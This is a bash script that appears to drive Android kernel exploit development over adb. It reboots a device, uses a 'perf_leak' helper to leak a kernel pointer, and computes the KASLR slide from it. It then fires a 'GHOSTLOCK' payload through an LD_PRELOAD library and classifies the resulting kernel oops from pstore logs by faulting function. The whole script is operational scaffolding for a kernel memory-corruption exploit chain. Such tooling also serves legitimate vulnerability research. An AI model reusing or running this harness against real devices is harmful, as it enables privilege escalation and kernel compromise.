#!/bin/bash
# Classify the FIRST oops after a payload fire with C=0xdead0000.
#   "ERASE"  -> fault at 0xdead0000 in rb_erase_cached  (step [7] stored)
#   "STEP5"  -> fault at 0x5/other in _raw_spin_trylock (stamp missed)
#   "OTHER"  -> anything else
S="${S:?serial}"
N=${N:-4}
A="timeout 12 adb -s $S"
wait_dev() { for _ in $(seq 1 50); do $A shell true >/dev/null 2>&1 && return 0; sleep 5; done; return 1; }

for r in $(seq 1 "$N"); do
  $A reboot >/dev/null 2>&1
  wait_dev || { echo "r$r nodev"; continue; }
  sleep 8
  ip=""
  for _ in $(seq 1 8); do
    ip=$($A shell "/data/local/tmp/perf_leak 200" 2>/dev/null | grep -E '^IP id=21' | head -1 | sed -E 's/.*ip=//' | tr -d '\r')
    [ -n "$ip" ] && break; sleep 5
  done
  [ -n "$ip" ] || { echo "r$r noip"; continue; }
  sl=$(python3 -c "print('%x' % (0x$ip - 0xffffff800808c148))") 
  $A shell "cd /data/local/tmp && env GHOSTLOCK_SLIDE=$sl GHOSTLOCK_PAYLOAD=1 GHOSTLOCK_POISON_R=1 \
      LD_PRELOAD=/data/local/tmp/preload.so timeout -s KILL 8 id </dev/null >/dev/null 2>&1" >/dev/null 2>&1
  sleep 5
  wait_dev >/dev/null 2>&1
  O=$($A shell "grep -A6 'Unable to handle' /sys/fs/pstore/console-ramoops-0 2>/dev/null | head -8" | tr 'a-z' 'A-Z')
  addr=$(echo "$O" | grep -oE 'AT VIRTUAL ADDRESS [0-9A-F]+' | head -1)
  pc=$(echo "$O" | grep -oE 'PC : [A-Z0-9_+X/]+' | head -1)
  case "$pc" in
    *RB_ERASE*) cls=ERASE;;
    *_RAW_SPIN_TRYLOCK*) cls=STEP5;;
    *) cls=OTHER;;
  esac
  echo "r$r slide=$sl $cls | $addr | $pc"
done
